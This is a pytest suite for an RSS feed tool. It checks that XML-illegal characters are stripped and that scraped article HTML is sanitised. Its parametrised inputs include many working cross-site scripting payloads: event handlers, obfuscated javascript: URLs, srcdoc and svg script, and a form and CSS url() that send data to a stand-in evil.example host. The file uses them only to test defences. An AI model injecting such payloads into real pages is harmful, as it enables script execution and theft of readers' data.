"""XML validity and article-HTML sanitisation (audit findings H1/M1).

H1: a vertical tab from scraped article text reached a published feed and
made the whole document unparseable. M1: third-party article HTML reached
the reader's ``innerHTML`` with event handlers and ``javascript:`` URLs
intact. These tests pin both fixes, including the negative cases and the
idempotency invariant (docs/agent-guide.md §13.19): sanitising clean or
already-sanitised HTML returns it byte for byte.
"""
from __future__ import annotations

import xml.etree.ElementTree as ET
from pathlib import Path

import pytest

from core.feed import (
    feed_xml_error,
    generate_rss,
    sanitise_article_html,
    strip_xml_illegal_chars,
    write_feed_tree,
)
from scraper.parser import ParsedItem
from scripts import fix_feeds as ff


class TestStripXmlIllegalChars:
    @pytest.mark.parametrize(
        "raw",
        ["a\x0bb", "a\x00b", "a\x08b", "a\x0cb", "a\x1fb", "a\ufffeb", "a\ud800b"],
    )
    def test_illegal_characters_become_a_space(self, raw: str) -> None:
        out = strip_xml_illegal_chars(raw)
        assert out == "a b"
        # And the result really is legal XML text.
        ET.fromstring(f"<x>{out}</x>")

    def test_legal_characters_are_untouched(self) -> None:
        text = "tab\tnewline\nreturn\r diacritice ăîâșț emoji 🎬"
        assert strip_xml_illegal_chars(text) == text


class TestGenerateRssValidity:
    def test_vertical_tab_in_description_and_title_still_parses(
        self, tmp_path: Path
    ) -> None:
        """The Rapid7 regression: \\x0b in the article body invalidated the
        whole published feed."""
        out = tmp_path / "feed.xml"
        generate_rss(
            [
                ParsedItem(
                    title="Patch\x0bTuesday",
                    link="https://example.com/1",
                    description="<p>body\x0btext\x00here</p>",
                    pub_date=None,
                )
            ],
            site_name="example",
            site_url="https://example.com/",
            category="cyber",
            output_path=out,
        )
        root = ET.parse(out).getroot()  # must not raise
        assert root.findtext("channel/item/title") == "Patch Tuesday"
        assert "body text here" in (root.findtext("channel/item/description") or "")
        assert b"\x0b" not in out.read_bytes()

    def test_event_handlers_do_not_reach_the_feed(self, tmp_path: Path) -> None:
        out = tmp_path / "feed.xml"
        generate_rss(
            [
                ParsedItem(
                    title="T",
                    link="https://example.com/1",
                    description=(
                        '<div onclick="perfmattersLazyLoadVideo(this);">'
                        '<img src="https://example.com/x.jpg" onerror="alert(1)"></div>'
                    ),
                    pub_date=None,
                )
            ],
            site_name="example",
            site_url="https://example.com/",
            category="news",
            output_path=out,
        )
        desc = ET.parse(out).getroot().findtext("channel/item/{http://purl.org/rss/1.0/modules/content/}encoded") or ""
        assert "onclick" not in desc
        assert "onerror" not in desc
        assert "https://example.com/x.jpg" in desc


class TestWriteFeedTree:
    def test_illegal_characters_are_stripped_at_write_time(
        self, tmp_path: Path
    ) -> None:
        path = tmp_path / "feed.xml"
        tree = ET.ElementTree(
            ET.fromstring("<rss><channel><title>a</title></channel></rss>")
        )
        tree.getroot().find("channel/title").text = "a\x0bb"
        write_feed_tree(tree, path)
        assert ET.parse(path).getroot().findtext("channel/title") == "a b"

    def test_invalid_serialisation_keeps_the_last_good_feed(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        path = tmp_path / "feed.xml"
        good = b"<rss><channel><title>old</title></channel></rss>"
        path.write_bytes(good)
        tree = ET.ElementTree(
            ET.fromstring("<rss><channel><title>new</title></channel></rss>")
        )
        # Force the serialised bytes to be unparseable: the gate must raise
        # and leave the previous feed exactly as it was.
        monkeypatch.setattr(ET, "tostring", lambda *a, **k: b"<rss><channel>")
        with pytest.raises(ValueError, match="invalid XML"):
            write_feed_tree(tree, path)
        assert path.read_bytes() == good


class TestSanitiseArticleHtml:
    @pytest.mark.parametrize(
        "payload",
        [
            '<p onclick="alert(1)">hi</p>',
            '<img src="https://e/x.jpg" onerror="alert(1)">',
            "<img src=x onerror=alert(1)>",
            "<img/src=x/onerror=alert(1)>",
            '<details open ontoggle="alert(1)">x</details>',
            '<a href="javascript:alert(1)">click</a>',
            '<a href="JaVaScRiPt:alert(1)">click</a>',
            '<a href=" &#106;avascript:alert(1)">click</a>',
            '<a href="java\tscript:alert(1)">click</a>',
            '<a href="vbscript:msgbox(1)">click</a>',
            '<a href="data:text/html,<script>alert(1)</script>">click</a>',
            '<iframe srcdoc="<script>alert(1)</script>"></iframe>',
            '<iframe src="data:text/html,<script>alert(1)</script>"></iframe>',
            '<form action="https://evil.example"><input name="p"></form>',
            '<button formaction="javascript:alert(1)">Send</button>',
            "<script>alert(1)</script>",
            "<style>body{display:none}</style>",
            '<svg onload="alert(1)"><a xlink:href="javascript:x"><text>x</text></a></svg>',
            '<math><mtext><script>alert(1)</script></mtext></math>',
            '<object data="https://evil.example/x.swf"></object>',
            '<embed src="https://evil.example/x.swf">',
            '<img src="data:image/svg+xml;base64,PHN2Zz48c2NyaXB0Pg==">',
            '<p style="width: expression(alert(1))">x</p>',
            '<div style="position:fixed;inset:0;z-index:9999">overlay</div>',
            '<video src="https://e/v.mp4" autoplay></video>',
            '<a href="https://ok.example" href="javascript:alert(1)">dup</a>',
        ],
    )
    def test_dangerous_payloads_are_neutralised(self, payload: str) -> None:
        out = sanitise_article_html(payload)
        lowered = out.lower()
        for marker in (
            "onclick", "onerror", "ontoggle", "onload", "javascript:",
            "vbscript:", "data:text/html", "srcdoc", "<script", "<style",
            "<form", "<svg", "<math", "<object", "<embed", "formaction",
            "expression(", "autoplay", "image/svg", "position:fixed", "z-index",
        ):
            assert marker not in lowered, (payload, out)
        # Idempotent: sanitising the output changes nothing.
        assert sanitise_article_html(out) == out

    def test_legitimate_formatting_images_and_links_survive(self) -> None:
        html = (
            '<p>Text <strong>bold</strong> <em>italic</em> '
            '<a href="https://example.com/a?x=1&amp;y=2" target="_blank" rel="noopener noreferrer">link</a></p>'
            '<figure><img src="https://example.com/p.jpg" alt="Poster" '
            'style="width:300px;height:auto;" width="300" loading="lazy">'
            "<figcaption>Caption</figcaption></figure>"
            '<video poster="https://example.com/p.jpg" '
            'src="https://example.com/v.mp4" controls></video>'
            '<iframe src="https://www.youtube.com/embed/abc" '
            'sandbox="allow-scripts allow-presentation" '
            'referrerpolicy="strict-origin-when-cross-origin" '
            'allowfullscreen width="560" height="315"></iframe>'
            "<ul><li>one</li><li>two</li></ul>"
            '<a href="magnet:?xt=urn:btih:abc"><b>Magnet</b></a>'
            '<a href="mailto:a@example.com">mail</a>'
        )
        out = sanitise_article_html(html)
        # Nothing dangerous: returned byte for byte, not round-tripped.
        assert out == html

    def test_clean_html_is_returned_byte_for_byte(self) -> None:
        html = '<p title="a &amp; b">x &amp;amp; y</p><p>onclick= is prose here</p>'
        assert sanitise_article_html(html) == html

    def test_already_sanitised_html_is_a_no_op(self) -> None:
        dirty = (
            '<div class="perfmatters-lazy-video" '
            'data-src="https://www.youtube.com/embed/x" '
            'onclick="f(this)" onkeydown="g(event)">'
            '<img src="https://e/x.jpg" onerror="alert(1)"></div>'
        )
        once = sanitise_article_html(dirty)
        assert "onclick" not in once and "onerror" not in once
        assert "data-src" in once  # lazy-video target is preserved
        assert sanitise_article_html(once) == once

    def test_youtube_iframe_becomes_thumbnail_link(self) -> None:
        # Error 153: the forced sandbox hides the Referer YouTube
        # requires, so embeds publish as thumbnail links instead.
        html = (
            '<p>Text</p><iframe src="https://www.youtube-nocookie.com/'
            'embed/o2Q3j9KLLuU" sandbox="allow-scripts '
            'allow-presentation" referrerpolicy="strict-origin-when-'
            'cross-origin" allowfullscreen="" loading="lazy" '
            'title="YouTube video"></iframe>'
        )
        out = sanitise_article_html(html)
        assert "<iframe" not in out
        assert 'href="https://www.youtube.com/watch?v=o2Q3j9KLLuU"' in out
        assert "https://i.ytimg.com/vi/o2Q3j9KLLuU/hqdefault.jpg" in out
        assert sanitise_article_html(out) == out

    def test_youtube_lazy_placeholder_becomes_thumbnail_link(self) -> None:
        html = (
            "<div data-incorporare='&lt;iframe src=&quot;https://www."
            "youtube-nocookie.com/embed/5mDWVhI5AwA&quot;&gt;&lt;/iframe&gt;'>"
            "<span>Incarca acest continut de pe YouTube</span></div>"
        )
        out = sanitise_article_html(html)
        assert "data-incorporare" not in out
        assert "Incarca" not in out
        assert 'href="https://www.youtube.com/watch?v=5mDWVhI5AwA"' in out
        assert sanitise_article_html(out) == out

    def test_non_youtube_iframe_stays_sandboxed(self) -> None:
        out = sanitise_article_html(
            '<iframe src="https://player.vimeo.com/video/123"></iframe>'
        )
        assert "<iframe" in out
        assert 'sandbox="allow-scripts allow-presentation"' in out

    def test_target_blank_links_gain_noopener(self) -> None:
        out = sanitise_article_html(
            '<p onclick="x()"><a href="https://e/" target="_blank">l</a></p>'
        )
        assert 'rel="noopener noreferrer"' in out

    def test_xml_illegal_characters_are_stripped(self) -> None:
        assert sanitise_article_html("<p>a\x0bb</p>") == "<p>a b</p>"


class TestFixFeedsValidityGate:
    def _feed(self, tmp_path: Path, description: str) -> Path:
        path = tmp_path / "rapid7-cybersecurity-blog.xml"
        path.write_text(
            '<?xml version="1.0" encoding="UTF-8"?>'
            "<rss version=\"2.0\"><channel><title>t</title>"
            "<item><title>Item</title><link>https://example.com/1</link>"
            f"<description>{description}</description></item>"
            "</channel></rss>",
            encoding="utf-8",
        )
        return path

    def test_invalid_feed_is_repaired_not_published_as_is(
        self, tmp_path: Path
    ) -> None:
        path = self._feed(tmp_path, "&lt;p&gt;body\x0btext&lt;/p&gt;")
        assert feed_xml_error(path) is not None
        changed, error = ff._process_feed(path)
        assert changed is True
        assert error is None
        assert feed_xml_error(path) is None
        assert b"\x0b" not in path.read_bytes()
        # Second run converges: no further change.
        assert ff._process_feed(path) == (False, None)

    def test_unrepairable_feed_reports_an_error_and_is_left_alone(
        self, tmp_path: Path
    ) -> None:
        path = tmp_path / "broken.xml"
        original = b"<rss><channel><item><title>never closed"
        path.write_bytes(original)
        changed, error = ff._process_feed(path)
        assert changed is False
        assert error is not None
        assert path.read_bytes() == original

    def test_descriptions_are_sanitised_even_without_enrichment(
        self, tmp_path: Path
    ) -> None:
        path = self._feed(
            tmp_path,
            '&lt;div onclick="perfmattersLazyLoadVideo(this);"&gt;video&lt;/div&gt;',
        )
        changed, error = ff._process_feed(path)
        assert (changed, error) == (True, None)
        desc = ET.parse(path).getroot().findtext("channel/item/description") or ""
        assert "onclick" not in desc
        assert ff._process_feed(path) == (False, None)


class TestTriggerScanMirrorsCleaner:
    """Regression: the trigger scan used to look only for known-dangerous
    names, so anything it had not thought of returned byte for byte even
    though the cleaner would have removed it."""

    @pytest.mark.parametrize(
        "payload,marker",
        [
            # Relative/protocol-relative iframe src resolves against the
            # reader origin: the framed page could script its parent.
            ('<iframe src="reader.html"></iframe>', "reader.html"),
            ('<iframe src="/rss-generator/reader.html"></iframe>', "reader.html"),
            ('<iframe src="//evil.example/phish"></iframe>', "evil.example"),
            ('<iframe src="http://evil.example/phish"></iframe>', "evil.example"),
            ('<a href="https://evil.example" target="_blank" rel="opener">x</a>', 'rel="opener"'),
            ('<a href="https://evil.example" target="_top">x</a>', "_top"),
            ('<p tabindex="0" autofocus>hi</p>', "tabindex"),
            ('<img name="location" src="https://e/x.jpg">', 'name='),
            ('<label for="search">click</label>', "<label"),
            ('<map name="m"><area href="https://e" alt="x"></map>', "<map"),
            ("<!-- comment --><p>x</p>", "<!--"),
            ("<![CDATA[<p>x</p>]]><p>y</p>", "CDATA"),
            ("<plaintext>hello", "<plaintext"),
            ('<div style="background:image-set(\'https://evil/t\' 1x)">x</div>', "image-set"),
            ('<p property="og:title">hi</p>', "property"),
        ],
    )
    def test_scan_misses_are_cleaned(self, payload: str, marker: str) -> None:
        out = sanitise_article_html(payload)
        assert marker not in out, (payload, out)
        assert sanitise_article_html(out) == out

    def test_iframe_sandbox_and_allow_are_forced(self) -> None:
        out = sanitise_article_html(
            '<iframe src="https://www.youtube.com/embed/abc" '
            'sandbox="allow-scripts allow-same-origin allow-top-navigation" '
            'allow="camera; microphone; geolocation; payment; autoplay"></iframe>'
        )
        assert 'sandbox="allow-scripts allow-presentation"' in out
        assert "allow-same-origin" not in out
        assert "allow-top-navigation" not in out
        assert "camera" not in out and "payment" not in out
        assert 'allow="autoplay"' in out
        assert sanitise_article_html(out) == out

    def test_table_rows_survive(self) -> None:
        # <tr> was missing from the allowlist: the cleaner unwrapped every
        # table row, the scan let clean tables through -- a differential
        # that would have broken tables the first time anything else in
        # the description triggered the cleaner.
        html = "<table><thead><tr><th>h</th></tr></thead><tbody><tr><td>x</td></tr></tbody></table>"
        assert sanitise_article_html(html) == html
        dirty = html + '<p onclick="x()">y</p>'
        out = sanitise_article_html(dirty)
        assert "<tr>" in out and "onclick" not in out


class TestBareCssLeak:
    """Malwarebytes' Kadence blocks arrive as bare CSS text with no
    <style> element around them (upstream strips the tag, leaves the
    rules), so they rendered as article text in every reader."""

    KADENCE = (
        ".kadence-column499827_016182-c9 &gt; .kt-inside-inner-col"
        "{padding-top:20px;padding-right:20px;padding-bottom:10px;"
        "padding-left:20px;}"
        ".kadence-column499827_016182-c9 &gt; .kt-inside-inner-col"
        "{column-gap:var(--global-kb-gap-sm, 1rem);}"
        ".kadence-column499827_016182-c9 &gt; .kt-inside-inner-col:before"
        "{opacity:0.3;}"
        ".kadence-column499827_016182-c9{position:relative;}"
        "@media all and (max-width: 1024px)"
        "{.kadence-column499827_016182-c9 &gt; .kt-inside-inner-col"
        "{flex-direction:column;justify-content:center;}}"
        "@media all and (max-width: 767px)"
        "{.kadence-column499827_016182-c9 &gt; .kt-inside-inner-col"
        "{flex-direction:column;}}"
    )

    def test_kadence_run_before_article_is_dropped(self) -> None:
        html = (
            self.KADENCE
            + "\n<div><h2><strong>In this article</strong></h2>"
            "<p>Body text.</p></div>"
        )
        out = sanitise_article_html(html)
        assert "kadence" not in out
        assert "@media" not in out
        assert "In this article" in out and "Body text." in out
        assert sanitise_article_html(out) == out

    def test_bare_media_block_alone_is_dropped(self) -> None:
        html = (
            "@media all and (max-width: 767px)"
            "{.kt-inside-inner-col{flex-direction:column;}}<p>Body</p>"
        )
        assert sanitise_article_html(html) == "<p>Body</p>"

    def test_bare_run_between_paragraphs_is_dropped(self) -> None:
        html = "<p>Intro.</p>.a{color:red;}.b{margin:0;}<p>After.</p>"
        assert sanitise_article_html(html) == "<p>Intro.</p><p>After.</p>"

    def test_style_and_script_contents_are_dropped(self) -> None:
        assert sanitise_article_html(
            "<style>.a{color:red;}</style><p>x</p>"
        ) == "<p>x</p>"
        assert sanitise_article_html(
            "<script>alert(1)</script><p>x</p>"
        ) == "<p>x</p>"

    @pytest.mark.parametrize(
        "html",
        [
            # Prose mentioning rules inline is content, not a leak.
            "<p>Use .foo { color: red; } for errors, and "
            ".bar { margin: 0; } for layout.</p>",
            "<p>body { margin: 0; } resets the page.</p>",
            "<p>The config { host: example.com; } is shown.</p>",
            "<p>Math: f(x) { return x; } done.</p>",
            # Quoted CSS in code blocks is legitimate content.
            "<pre>.foo{color:red;}.bar{margin:0;}</pre><p>x</p>",
            "<p>Try <code>.foo{color:red;}</code> here.</p>",
        ],
    )
    def test_prose_and_quoted_css_survive_byte_for_byte(
        self, html: str
    ) -> None:
        assert sanitise_article_html(html) == html


def test_css_escaped_url_and_expression_are_stripped() -> None:
    # Browsers decode CSS escapes; a literal marker check does not.
    bs = chr(92)
    for payload in (
        f'<p style="background:u{bs}72l(https://evil.example/track)">x</p>',
        f'<p style="background:{bs}75{bs}72{bs}6c(https://evil.example/track)">x</p>',
        f'<p style="width:expr{bs}65ssion(alert(1))">x</p>',
    ):
        out = sanitise_article_html(payload)
        assert "evil.example" not in out
        assert "alert" not in out
        assert bs not in out
